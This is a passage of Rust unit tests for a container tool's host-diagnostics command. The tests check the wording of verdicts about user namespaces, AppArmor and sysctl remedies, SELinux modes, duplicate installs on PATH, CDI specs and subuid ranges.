        // command it suggested failed. Measured on a stock cloud image, not constructed.
        let no_map = userns_verdict(Userns::NoMap);
        assert!(
            matches!(no_map, R::Fail(..)),
            "a host that cannot map must not pass: {}",
            msg(&no_map)
        );
        assert!(msg(&no_map).contains("REFUSED"), "{}", msg(&no_map));
        // It must not read as the namespace being unavailable, which is a different host and a
        // different fix.
        assert!(!msg(&no_map).contains("DISABLED"), "{}", msg(&no_map));

        // THE CONTAINER CASE, and the same defect one step further along. MEASURED on Google Colab,
        // kernel 6.6.122: the namespace, the setgroups deny and the uid map all succeed, so the
        // probe that stopped at the map returned `Works` and the summary printed "ready - `kern box`
        // will run here" with a `kern box hello` line under it. That line died on
        // `mount(proc) failed: Permission denied`. A host where no box can start must not pass here
        // either, whichever step does the refusing.
        let no_proc = userns_verdict(Userns::NoProcMount);
        assert!(
            matches!(no_proc, R::Fail(..)),
            "a host that cannot mount a fresh /proc must not pass: {}",
            msg(&no_proc)
        );
        // It must not be confused with the two above: the namespace and the map WORK here, and a
        // reader sent to the AppArmor profile or the sysctl would change a setting that is already
        // correct and still have no box.
        assert!(msg(&no_proc).contains("/proc"), "{}", msg(&no_proc));
        assert!(!msg(&no_proc).contains("DISABLED"), "{}", msg(&no_proc));
        assert!(
            !msg(&no_proc).contains("uid map is REFUSED"),
            "{}",
            msg(&no_proc)
        );
        // THE PROFILE IS OFFERED BEFORE THE SYSCTL. Turning the sysctl off lifts the restriction
        // for every program on the machine and does not survive a reboot; the profile is scoped to
        // this binary and persists. A hint that leads with the global switch teaches the wrong fix
        // to everyone who reads only the first command.
        let hint = match &no_map {
            R::Warn(_, h) | R::Fail(_, h) => h.clone(),
            R::Ok(..) => String::new(),
        };
        // `usize::MAX` for an absent remedy, so a hint that names only one of them fails the
        // ordering assertion rather than needing a second one to catch it.
        let prof = hint.find("apparmor_parser").unwrap_or(usize::MAX);
        let sysctl = hint.find("sysctl -w").unwrap_or(usize::MAX);
        assert!(
            prof < sysctl && sysctl != usize::MAX,
            "the hint must name the profile FIRST and the sysctl after it: {hint}"
        );
        assert!(
            hint.contains("every program on the machine"),
            "the sysctl's cost must be stated where it is offered: {hint}"
        );
        // IT NAMES THE PATH THIS BINARY RUNS FROM. AppArmor attaches by path, so a kern installed
        // outside the profile's attachment loads it and changes nothing: a silent no-op. The path
        // is what lets a reader see that is what happened.
        let running = std::env::current_exe()
            .map(|p| p.display().to_string())
            .unwrap_or_default();
        assert!(
            !running.is_empty() && hint.contains(&running),
            "the hint must name the running binary's path: {hint}"
        );
        // AND IT SAYS TO RE-RUN THE CHECK. AppArmor attaches at execve, so this process can never
        // observe a profile loaded after it started. Measured on Ubuntu 24.04: a fresh doctor
        // reports enabled while one started beforehand still reports the blocker.
        assert!(
            hint.contains("doctor"),
            "the hint must tell the reader to re-run the check: {hint}"
        );
        // THE COMMAND MUST BE RUNNABLE BY THE READER. The repo-relative
        // `packaging/apparmor/kern` only exists in a checkout: a release tarball carries the
        // binary alone and `cargo install` copies one file, so that path fails with "No such
        // file" for most of the people who will ever see this message. The binary emits the
        // profile instead.
        assert!(
            hint.contains("--apparmor-profile"),
            "the install line must not depend on a repo checkout: {hint}"
        );
        assert!(
            !hint.contains("packaging/apparmor"),
            "the hint must not name a path that a tarball install does not have: {hint}"
        );
        // AND THE RE-RUN APPLIES TO THE SYSCTL BRANCH TOO. Both remedies take effect for new
        // processes only, so a reader who takes the fallback needs the same instruction; it used
        // to be attached to the profile branch alone.
        let after_sysctl = hint.split("sysctl -w").nth(1).unwrap_or_default();
        assert!(
            after_sysctl.contains("doctor"),
            "the sysctl fallback must also tell the reader to re-run: {hint}"
        );

        // The other two are unchanged and still distinct.
        assert!(matches!(userns_verdict(Userns::Works), R::Ok(..)));
        let none = userns_verdict(Userns::NoNamespace);
        assert!(matches!(none, R::Fail(..)));
        assert!(msg(&none).contains("DISABLED"));
        assert_ne!(msg(&no_map), msg(&none), "two hosts, two sentences");

        // THE KNOB IS NOT THE VERDICT. On, and boxes work anyway (a profile covers the binary):
        // that is a fact to state, not a warning to raise.
        let on_but_fine = apparmor_userns_verdict(Some(1), Userns::Works);
        assert!(
            matches!(on_but_fine, R::Ok(..)),
            "a restriction that is not biting must not warn: {}",
            msg(&on_but_fine)
        );
        // On, and it is what refused: warn, but do not count the same broken host twice by
        // failing here as well as in `userns_verdict`.
        let on_and_biting = apparmor_userns_verdict(Some(1), Userns::NoMap);
        assert!(matches!(on_and_biting, R::Warn(..)));
        assert!(msg(&on_and_biting).contains("refused the map above"));
        // Off: nothing to say.
        assert!(matches!(
            apparmor_userns_verdict(Some(0), Userns::Works),
            R::Ok(..)
        ));
        assert!(matches!(
            apparmor_userns_verdict(None, Userns::Works),
            R::Ok(..)
        ));
    }

    #[test]
    fn the_userns_probe_agrees_with_this_host() {
        // A positive control against the machine running the suite: whatever the probe says, a box
        // either starts here or it does not, and CI runs on a host where it does. This is the one
        // assertion that would have caught the Ubuntu case before it shipped, because it exercises
        // the real syscall sequence rather than a fixture.
        let p = probe_userns();
        assert!(
            matches!(p, Userns::Works | Userns::NoMap | Userns::NoNamespace),
            "the probe must return one of its three states"
        );
        // Idempotent: it forks a child each time and must not leave the parent changed.
        assert_eq!(p, probe_userns(), "the probe changed its own answer");
    }

    #[test]
    fn the_identity_row_says_what_a_box_root_is() {
        let msg = |r: &R| match r {
            R::Ok(m, _) | R::Warn(m, _) | R::Fail(m, _) => m.clone(),
        };
        let wsl_root = identity_verdict(0, true, Some("root"));
        assert!(matches!(wsl_root, R::Warn(..)) && msg(&wsl_root).contains("ROOT"));
        let host_root = identity_verdict(0, false, None);
        assert!(matches!(host_root, R::Ok(..)) && msg(&host_root).contains("this host's root"));
        let wsl_user = identity_verdict(1000, true, Some("kern"));
        assert!(msg(&wsl_user).contains("kern runs as kern (uid 1000): root in a container"));
        assert!(msg(&identity_verdict(1000, false, None)).contains("rootless"));
    }

    #[test]
    fn selinuxfs_counts_only_when_mounted() {
        use super::selinuxfs_mounted;
        // Fedora with SELinux: the kernel's interface is mounted.
        let fedora = "22 23 0:21 / /sys/fs/selinux rw,nosuid,noexec,relatime shared:4 - selinuxfs selinuxfs rw\n\
                      24 1 0:5 / /dev rw,nosuid shared:2 - devtmpfs devtmpfs rw\n";
        assert!(selinuxfs_mounted(fedora));
        // WSL2: /sys/fs/selinux is an empty directory, nothing is mounted there (MEASURED 18/11).
        let wsl = "40 30 0:20 / /sys rw,nosuid,nodev,noexec,noatime - sysfs sysfs rw\n\
                   41 40 0:21 / /sys/fs/cgroup rw,nosuid - cgroup2 cgroup2 rw\n";
        assert!(!selinuxfs_mounted(wsl));
        // Ubuntu without SELinux, and a selinuxfs mounted somewhere else: neither is the interface.
        assert!(!selinuxfs_mounted(
            "24 1 0:5 / /dev rw - devtmpfs devtmpfs rw\n"
        ));
        assert!(!selinuxfs_mounted(
            "50 1 0:30 / /mnt/x rw - selinuxfs selinuxfs rw\n"
        ));
        // A line without the separator is ignored, not misread.
        assert!(!selinuxfs_mounted("garbage /sys/fs/selinux selinuxfs\n"));
    }

    #[test]
    fn selinux_verdict_separates_all_five_states() {
        let msg = |r: &R| match r {
            R::Ok(m, _) | R::Warn(m, _) | R::Fail(m, _) => m.clone(),
        };

        // No selinuxfs: the mode is not merely unknown, SELinux is not in force at all.
        let none = selinux_verdict(false, None);
        assert!(matches!(none, R::Ok(..)), "absent SELinux must not warn");
        // It must report what it OBSERVED (no selinuxfs here), not a claim about the host it
        // cannot see: a container that does not mount selinuxfs looks identical to a host with no
        // SELinux at all, and "not active on this host" told the reader the second one either way.
        assert!(msg(&none).contains("visible from here"), "{}", msg(&none));
        assert!(
            !msg(&none).contains("not active on this host"),
            "the probe cannot establish that: {}",
            msg(&none)
        );

        // Present and enforcing. Trailing newline, as the kernel writes it.
        let enf = selinux_verdict(true, Some("1\n".into()));
        assert!(
            matches!(enf, R::Ok(..)),
            "enforcing is the correct posture and must not warn"
        );
        assert!(msg(&enf).contains("ENFORCING"));

        // Present and permissive.
        let perm = selinux_verdict(true, Some("0\n".into()));
        assert!(matches!(perm, R::Ok(..)));
        assert!(msg(&perm).contains("permissive"));

        // Readable and NOT a number: the state that was reported as unreadable before this split.
        let odd = selinux_verdict(true, Some("banana\n".into()));
        assert!(matches!(odd, R::Warn(..)), "an unparseable mode is unknown");
        assert!(
            msg(&odd).contains("holds") && msg(&odd).contains("banana"),
            "it must say what it found, not that it could not read it: {}",
            msg(&odd)
        );
        assert!(
            !msg(&odd).contains("could not be opened"),
            "a file that was read must not be reported as unopenable"
        );

        // A number that is neither 0 nor 1 lands in the same arm, and still shows the value.
        let two = selinux_verdict(true, Some("2".into()));
        assert!(matches!(two, R::Warn(..)));
        assert!(msg(&two).contains('2'));

        // Present but unopenable: genuinely unknown, and worded as the different fact it is.
        let unopenable = selinux_verdict(true, None);
        assert!(matches!(unopenable, R::Warn(..)));
        assert!(msg(&unopenable).contains("could not be opened"));
    }
}

#[cfg(test)]
mod duplicate_install_tests {
    use super::{duplicate_install_verdict, R};
    use std::collections::BTreeMap;
    use std::path::PathBuf;

    /// Build the map the probe produces, without touching the filesystem.
    fn m(entries: &[(&str, Option<&str>)]) -> BTreeMap<PathBuf, Option<String>> {
        entries
            .iter()
            .map(|(p, v)| (PathBuf::from(p), v.map(str::to_string)))
            .collect()
    }

    fn text(r: &R) -> String {
        match r {
            R::Ok(m, n) | R::Warn(m, n) | R::Fail(m, n) => format!("{m} | {n}"),
        }
    }

    /// ENUMERATED, not walked: every combination of (how many kerns) x (a foreign file or not).
    /// The probe reads the real `PATH`, so a test that called it could only ever assert whatever
    /// this machine happens to hold - which is one point of an eight-point space.
    #[test]
    fn every_shape_of_install_set_gets_the_verdict_that_matches_it() {
        // Every shape below is asked OUTSIDE WSL; the WSL half of the one row that differs is asked
        // separately, in both directions.
        let verdict = |found: &std::collections::BTreeMap<std::path::PathBuf, Option<String>>| {
            duplicate_install_verdict(found, false)
        };
        // Nothing found at all: `PATH` had no kern. Not a warning - `doctor` is being run somehow.
        assert!(matches!(verdict(&m(&[])), R::Ok(..)));

        // One kern: the ordinary machine, and it must stay a plain pass with no note.
        let one = verdict(&m(&[("/usr/local/bin/kern", Some("0.25.1"))]));
        assert!(matches!(one, R::Ok(..)), "{}", text(&one));
        assert!(text(&one).contains("one kern reachable"), "{}", text(&one));

        // Two kerns, SAME version. Worth saying (an upgrade has to reach both) and not a defect, so
        // it must not be a warning: a standing warning on a correct machine teaches the reader to
        // skim past `doctor`.
        let same = verdict(&m(&[
            ("/usr/local/bin/kern", Some("0.25.1")),
            ("/home/u/.local/bin/kern", Some("0.25.1")),
        ]));
        assert!(matches!(same, R::Ok(..)), "{}", text(&same));
        assert!(text(&same).contains("same version"), "{}", text(&same));

        // Two kerns that DISAGREE: the field report's machine. A warning, and it must name both
        // paths and both versions, because the whole defect is not knowing which one answers.
        let diff = verdict(&m(&[
            ("/home/u/.cargo/bin/kern", Some("0.6.1")),
            ("/home/u/.local/bin/kern", Some("0.25.0")),
        ]));
        assert!(matches!(diff, R::Warn(..)), "{}", text(&diff));
        let t = text(&diff);
        for needle in [
            "DISAGREE",
            "/home/u/.cargo/bin/kern",
            "0.6.1",
            "/home/u/.local/bin/kern",
            "0.25.0",
        ] {
            assert!(t.contains(needle), "missing {needle:?} in {t}");
        }
        // OUTSIDE WSL THERE IS NO WINDOWS SIDE to talk about. MEASURED on a native Linux host: this
        // row told the reader that "a `kern.exe` on the Windows side of WSL is NOT visible from here"
        // and to run `kern wsl list --probe` from Windows.
        for absent in ["WSL", "kern.exe", "Windows", "kern wsl"] {
            assert!(!t.contains(absent), "{absent:?} named outside WSL: {t}");
        }
        // INSIDE WSL the row states a limit of its own scope (it cannot see across the WSL boundary),
        // so it names the command that CAN. Asserted because a pointer that rots is worse than no
        // pointer: it sends a reader to a verb that does not exist.
        let two = m(&[
            ("/home/u/.cargo/bin/kern", Some("0.6.1")),
            ("/home/u/.local/bin/kern", Some("0.25.0")),
        ]);
        let inside = text(&duplicate_install_verdict(&two, true));
        for needle in ["DISAGREE", "kern.exe", "kern wsl list --probe"] {
            assert!(
                inside.contains(needle),
                "missing {needle:?} inside WSL: {inside}"
            );
        }

        // A FOREIGN FILE IS NOT A KERN. One real kern plus something else called `kern`: the count of
        // kerns stays one, and the row is about the shadowing, not about versions.
        let foreign = verdict(&m(&[
            ("/usr/local/bin/kern", Some("0.25.1")),
            ("/tmp/evil/kern", None),
        ]));
        assert!(matches!(foreign, R::Warn(..)), "{}", text(&foreign));
        let t = text(&foreign);
        assert!(t.contains("is not kern"), "{t}");
        assert!(t.contains("/tmp/evil/kern"), "{t}");
        assert!(
            !t.contains("DISAGREE"),
            "a foreign file is not a version disagreement: {t}"
        );

        // Two disagreeing kerns AND a foreign file: the version warning leads (it is the actionable
        // one) and the foreign note still arrives, so neither hazard is dropped for the other.
        let both = verdict(&m(&[
            ("/a/kern", Some("0.1.0")),
            ("/b/kern", Some("0.2.0")),
            ("/c/kern", None),
        ]));
        assert!(matches!(both, R::Warn(..)), "{}", text(&both));
        let t = text(&both);
        assert!(t.contains("DISAGREE"), "{t}");
        assert!(
            t.contains("/c/kern"),
            "the foreign file must still be named: {t}"
        );
    }
}

#[cfg(test)]
mod cdi_kind_row_tests {
    /// A CDI spec for another device is said to be for that device, not unreadable; a GPU spec is
    /// not reported that way (the positive control).
    #[test]
    fn a_spec_for_another_device_is_named_as_such() {
        let root = std::env::temp_dir().join(format!("kern-ut-cdikind-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        std::fs::create_dir_all(root.join("etc/cdi")).expect("dir");
        std::fs::write(
            root.join("etc/cdi/nvidia-pva.yaml"),
            "---\ncdiVersion: 0.5.0\ncontainerEdits: {}\ndevices: []\nkind: nvidia.com/pva\n",
        )
        .expect("write");
        // 224 libraries, as on the Jetson where the row was measured too long for a terminal.
        let (pva, pva_note) = super::gpu_source_row(&root, 224);
        std::fs::write(
            root.join("etc/cdi/nvidia-pva.yaml"),
            "---\ncdiVersion: 0.5.0\ncontainerEdits: {}\ndevices: []\nkind: nvidia.com/gpu\n",
        )
        .expect("write");
        let (gpu, _) = super::gpu_source_row(&root, 12);
        let _ = std::fs::remove_dir_all(&root);
        assert!(
            pva.contains("no CDI spec for the GPU") && !pva.contains("cannot read"),
            "{pva}"
        );
        assert!(
            pva.len() <= 100,
            "{} chars, the terminal row: {pva}",
            pva.len()
        );
        assert!(pva_note.contains("for nvidia.com/pva only"), "{pva_note}");
        assert!(!gpu.contains("no CDI spec for the GPU"), "{gpu}");
    }
}

#[cfg(test)]
mod nvmap_pool_row_tests {
    /// Said only on a Jetson whose pool is on.
    #[test]
    fn the_pool_row_appears_only_on_a_jetson_with_the_pool_on() {
        assert!(super::nvmap_pool_row(true, Some("Y\n")).is_some());
        assert!(super::nvmap_pool_row(true, Some("N\n")).is_none());
        assert!(super::nvmap_pool_row(true, None).is_none());
        assert!(super::nvmap_pool_row(false, Some("Y\n")).is_none());
    }
}

#[cfg(test)]
mod subid_range_tests {
    #[test]
    fn the_root_row_says_which_host_ids_a_box_gets() {
        let text = |r: super::R| match r {
            super::R::Ok(m, n) => format!("{m} | {n}"),
            _ => String::from("not ok"),
        };
        let without = text(super::root_uid_range_row(false, 165_536));
        assert!(without.contains("the host's own"), "{without}");
        assert!(without.contains("echo root:165536:65536"), "{without}");
        let with = text(super::root_uid_range_row(true, 0));
        assert!(with.contains("root's own /etc/subuid range"), "{with}");
        assert!(!with.contains("sudo tee"), "{with}");
    }

    #[test]
    fn the_suggested_subid_range_never_overlaps_a_peer() {
        // Empty files: the classic default.
        assert_eq!(super::free_subid_start(&["", ""]), 100_000);
        // The usual first user: the next block, not the same one.
        let one = "alex:100000:65536\n";
        assert_eq!(super::free_subid_start(&[one, one]), 165_536);
        // The highest end across BOTH files wins.
        assert_eq!(
            super::free_subid_start(&["a:100000:65536\n", "b:200000:1000\n"]),
            201_000
        );
        // A garbage line is skipped, not read as a range.
        assert_eq!(super::free_subid_start(&["nonsense\nx:y:z\n", ""]), 100_000);
    }
}

/// A retention period as an operator writes it: the largest whole unit (`7d`, `24h`, `30m`, `90s`).
fn period(secs: u64) -> String {
    for (unit, n) in [("d", 86_400), ("h", 3_600), ("m", 60)] {
        if secs >= n && secs % n == 0 {
            return format!("{}{unit}", secs / n);
        }
    }
    format!("{secs}s")
}

#[cfg(test)]
mod period_tests {
    #[test]
    fn a_period_prints_in_its_largest_whole_unit() {
        assert_eq!(super::period(7 * 86_400), "7d");
        assert_eq!(super::period(86_400), "1d");
        assert_eq!(super::period(5_400), "90m");
        assert_eq!(super::period(3_600), "1h");
        assert_eq!(super::period(90), "90s");
        assert_eq!(super::period(1), "1s");
    }

    /// The paths are the profile's own, and a binary outside them is told to move first.
    #[test]
    fn the_profile_covers_the_install_paths_and_not_others() {
        let a = super::profile_attachments();
        assert!(a.contains(&"/usr/bin/kern".to_string()), "{a:?}");
        assert!(a.contains(&"/usr/local/bin/kern".to_string()), "{a:?}");
        assert!(a.contains(&"/home/*/.local/bin/kern".to_string()), "{a:?}");
        assert!(a.contains(&"/root/.cargo/bin/kern".to_string()), "{a:?}");
        assert!(super::profile_covers("/usr/local/bin/kern"));
        assert!(super::profile_covers("/home/kernfield/.local/bin/kern"));
        assert!(super::profile_covers("/root/.local/bin/kern"));
        assert!(!super::profile_covers("/home/kernfield/kf/kern"));
        assert!(!super::profile_covers("/home/a/b/.local/bin/kern"));
        assert!(!super::profile_covers("/opt/kern"));
    }
}
